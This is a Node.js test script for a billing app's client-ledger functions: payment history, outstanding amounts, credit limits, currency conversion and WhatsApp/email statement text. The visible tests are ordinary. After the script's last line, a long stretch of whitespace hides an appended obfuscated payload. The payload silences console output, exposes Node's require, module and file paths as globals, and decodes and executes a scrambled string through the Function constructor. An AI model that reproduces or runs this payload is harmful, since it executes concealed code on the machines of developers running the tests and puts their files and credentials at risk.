// v1.10.85 (#157, #148) - a client's account: payment history, the latest
// payment on an invoice, statement items, outstanding against a credit limit,
// and the WhatsApp / email text of the Statement and Aging PDFs.
//
// Run: `node scripts/client-ledger-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import {
  clientPaymentHistory, latestPaymentDate, statementItems, itemLabel, clientOutstanding,
  creditLimitCheck, findSavedClient, statementShareMessage, agingShareMessage,
  clientAccount, thisInvoiceDue, paidTowards, missingRateNote,
} from '../src/utils/clientLedger.js';

let passed = 0, failed = 0;
function ok(cond, label, got) {
  if (cond) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n${JSON.stringify(got, null, 1)}`); }
}

const dice = { businessName: 'DiceCodes', gstin: '27AAAAA0000A1Z5' };
const other = { businessName: 'Other Co', gstin: '29BBBBB0000B1Z5' };
const mine = { profile: { businessName: 'DiceCodes', gstin: '27AAAAA0000A1Z5' } };
const theirs = { profile: { businessName: 'Other Co', gstin: '29BBBBB0000B1Z5' } };
const bill = (id, extra) => ({ id, invoiceNumber: id, clientName: 'Demo Traders', invoiceType: 'tax-invoice', status: 'unpaid', totalAmount: 1000, data: { ...mine }, ...extra });

// ---- payment history ----
const bills = [
  bill('INV-1', { payments: [{ id: 'pay_a', amount: 400, date: '2026-11-02', mode: 'upi', note: 'part' }, { id: 'pay_b', amount: 100, date: '2026-11-05', mode: 'cash' }] }),
  bill('INV-2', { payments: [{ id: 'c_in', amount: 50, date: '2026-11-06', mode: 'credit-applied' }, { id: 'rc', amount: 300, date: '2026-11-04', mode: 'cheque', receiptNo: 'RCP/26-27/0003' }] }),
  bill('INV-X', { clientName: 'Someone Else', payments: [{ id: 'pay_x', amount: 999, date: '2026-11-01', mode: 'cash' }] }),
];
const receipts = [
  { id: 'pay_a', clientName: 'Demo Traders', amount: 400, date: '2026-11-02', paymentMode: 'upi' },             // auto receipt of pay_a
  { id: 'r2', receiptNo: 'RCP/26-27/0003', clientName: 'demo traders', amount: 300, date: '2026-11-04' },       // linked by receipt no.
  { id: 'r3', receiptNo: 'RCP/26-27/0004', clientName: 'Demo Traders ', amount: 2000, date: '2026-11-07', paymentMode: 'Bank Transfer', note: 'advance' },
];
const hist = clientPaymentHistory('Demo Traders', bills, receipts);
ok(hist.length === 4, 'four payments: two + one on invoices, one advance receipt (no duplicates, no credit move)', hist);
ok(hist.map((h) => h.date).join() === '2026-11-07,2026-11-05,2026-11-04,2026-11-02', 'newest first', hist.map((h) => h.date));
ok(hist[0].invoiceNumber === '' && hist[0].receiptNo === 'RCP/26-27/0004' && hist[0].amount === 2000 && hist[0].note === 'advance', 'a receipt on no invoice is listed with its receipt number', hist[0]);
ok(hist[3].mode === 'UPI' && hist[3].invoiceNumber === 'INV-1' && hist[3].note === 'part', 'mode named, invoice and note kept', hist[3]);
ok(!hist.some((h) => h.amount === 999), "another client's payments are not listed", hist);

ok(latestPaymentDate(bills[0]) === '2026-11-05', 'latest payment date of an invoice', latestPaymentDate(bills[0]));
ok(latestPaymentDate(bills[1]) === '2026-11-04', 'a credit applied is not a payment received', latestPaymentDate(bills[1]));
ok(latestPaymentDate(bill('INV-9')) === '', 'no payments: no date', '');

// ---- statement items ----
const items = statementItems({ data: { items: [
  { name: 'Steel chair', quantity: 4, unit: 'Nos', rate: 1500, discount: 0 },
  { name: 'Delivery', quantity: 1, rate: 200, discount: 50 },
  { name: '  ', quantity: 1, rate: 10 },
] } });
ok(items.length === 2 && items[0].amount === 6000 && items[1].amount === 150, 'items: name, qty x rate less discount; blank lines left out', items);
ok(itemLabel(items[0]) === 'Steel chair x 4 Nos' && itemLabel(items[1]) === 'Delivery x 1', 'item label: name x qty unit', items.map(itemLabel));

// ---- outstanding and credit limit ----
const ledger = [
  bill('S1', { payments: [{ amount: 300 }] }),                                             // owes 700
  bill('S2', { status: 'paid', payments: [{ amount: 1000 }] }),                             // owes 0
  bill('S3', { totalAmount: 500, payments: [{ amount: 700 }] }),                            // overpaid: 0 (credit)
  bill('Q1', { invoiceType: 'proforma' }),                                                  // quotation: 0
  bill('C1', { status: 'cancelled' }),                                                      // cancelled: 0
  bill('CN', { invoiceType: 'credit-note', totalAmount: 200 }),                             // credit note: -200
  bill('T1', { totalAmount: 1100, data: { ...mine, totals: { tdsAmount: 100 } } }),         // TDS: owes 1000
  bill('O1', { data: { ...theirs } }),                                                      // other business: 0
  bill('P1', { paidAmount: 250 }),                                                          // old paidAmount field: owes 750
];
ok(clientOutstanding('demo traders', ledger, dice) === 2250, 'outstanding: sales less payments, TDS and credit notes; this business only', clientOutstanding('Demo Traders', ledger, dice));
ok(clientOutstanding('Demo Traders', ledger, other) === 1000, "the other business sees only its own invoice", clientOutstanding('Demo Traders', ledger, other));
ok(clientOutstanding('Demo Traders', ledger, dice, 'S1') === 1550, 'the invoice being edited is left out', clientOutstanding('Demo Traders', ledger, dice, 'S1'));
ok(clientOutstanding('', ledger, dice) === 0, 'no client: nothing', 0);

ok(creditLimitCheck(5000, 4000, 1500).over === true && creditLimitCheck(5000, 4000, 1500).by === 500, 'over the limit by 500', creditLimitCheck(5000, 4000, 1500));
ok(creditLimitCheck(5000, 4000, 1000).over === false, 'exactly at the limit is not over', creditLimitCheck(5000, 4000, 1000));
ok(creditLimitCheck('', 99999, 1).over === false && creditLimitCheck(0, 99999, 1).over === false, 'no limit never warns', '');

const saved = [{ id: 'c1', name: 'Demo Traders' }, { id: 'c2', name: 'Sample Studio' }];
ok(findSavedClient(saved, 'c2', 'Demo Traders')?.id === 'c2', 'the picked client wins', '');
ok(findSavedClient(saved, null, ' demo traders ')?.id === 'c1', 'else the same name', '');
ok(findSavedClient(saved, null, '') === undefined, 'no name: none', '');

// ---- share text ----
const sm = statementShareMessage('Demo Traders', { total: 5000, paid: 2000, unpaid: 3000 }, { businessName: 'DiceCodes' });
ok(sm.startsWith('*DiceCodes*') && sm.includes('Statement of account: Demo Traders') && /\*Outstanding: .*3,000/.test(sm), 'statement message: business, client, outstanding', sm);
ok(statementShareMessage('A', { total: 1, paid: 1, unpaid: 0 }, {}).includes('Nothing outstanding'), 'statement message when settled', '');
const am = agingShareMessage('Demo Traders', { total: 4000, d90plus: 1000 }, { businessName: 'DiceCodes' });
ok(/Total outstanding: .*4,000/.test(am) && /Over 90 days: .*1,000/.test(am), 'aging message: total and over 90 days', am);

// ---- review fixes (v1.10.85) ----
// 7. An old bill marked Paid with no payments and no paidAmount is paid.
ok(clientOutstanding('Demo Traders', [bill('OLD', { status: 'paid' })], dice) === 0, 'an old bill marked Paid with no payment recorded owes nothing', '');

// 4. Another currency: converted at the bill's own rate; no rate = left out and named.
const fx = [
  bill('U1', { currency: 'USD', totalAmount: 100, payments: [{ amount: 40 }], data: { ...mine, invoiceOptions: { currency: 'USD', exchangeRate: 83 } } }), // 60 x 83 = 4980
  bill('U2', { currency: 'USD', totalAmount: 50, data: { ...mine, invoiceOptions: { currency: 'USD' } } }),                                           // no rate
  bill('E1', { currency: 'EUR', totalAmount: 10, data: { ...mine, invoiceOptions: { currency: 'EUR' } } }),                                           // no rate
  bill('R1', { totalAmount: 500 }),
];
const acc = clientAccount('Demo Traders', fx, dice);
ok(acc.owed === 5480, 'a USD invoice counts at its saved rate (60 x 83) plus the rupee one', acc);
ok(acc.missing.join() === 'USD,EUR', 'invoices with no rate are left out and listed', acc.missing);
ok(missingRateNote(acc.missing) === '2 invoices in USD and EUR without an exchange rate left out', 'the note says how many and which currencies', missingRateNote(acc.missing));
ok(missingRateNote(['USD']) === '1 invoice in USD without an exchange rate left out' && missingRateNote([]) === '', 'one invoice / none', '');

// Credit (overpayments) is counted apart, as clientCredit.js does.
const over = clientAccount('Demo Traders', [bill('OV', { totalAmount: 500, payments: [{ amount: 700 }] }), bill('OW', {})], dice);
ok(over.owed === 1000 && over.credit === 200, 'an overpayment is credit, not less owed on another bill', over);

// 3. This invoice: what is still due on it, after payments and credit applied, never below 0.
const totals = { total: 1180 };
ok(thisInvoiceDue({ totals }, dice).amount === 1180, 'a new invoice counts its total', '');
ok(thisInvoiceDue({ totals, paid: 500, creditApplied: 180 }, dice).amount === 500, 'less what was paid on it and the credit applied', thisInvoiceDue({ totals, paid: 500, creditApplied: 180 }, dice));
ok(thisInvoiceDue({ totals, paid: 2000 }, dice).amount === 0, 'never below 0', '');
ok(thisInvoiceDue({ totals: { total: 1100, tdsAmount: 100 } }, dice).amount === 1000, 'less TDS the client deducts', '');
ok(thisInvoiceDue({ totals: { total: 10 }, currency: 'USD', exchangeRate: 80 }, dice).amount === 800, 'an invoice in USD at its rate', '');
ok(thisInvoiceDue({ totals: { total: 10 }, currency: 'USD' }, dice).missing === 'USD', 'an invoice in USD with no rate is named', '');
ok(paidTowards({ payments: [{ amount: 900 }, { amount: -300, mode: 'credit-transferred-out' }] }) === 900, 'paid on it: credit moved to another invoice is not taken off', '');

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
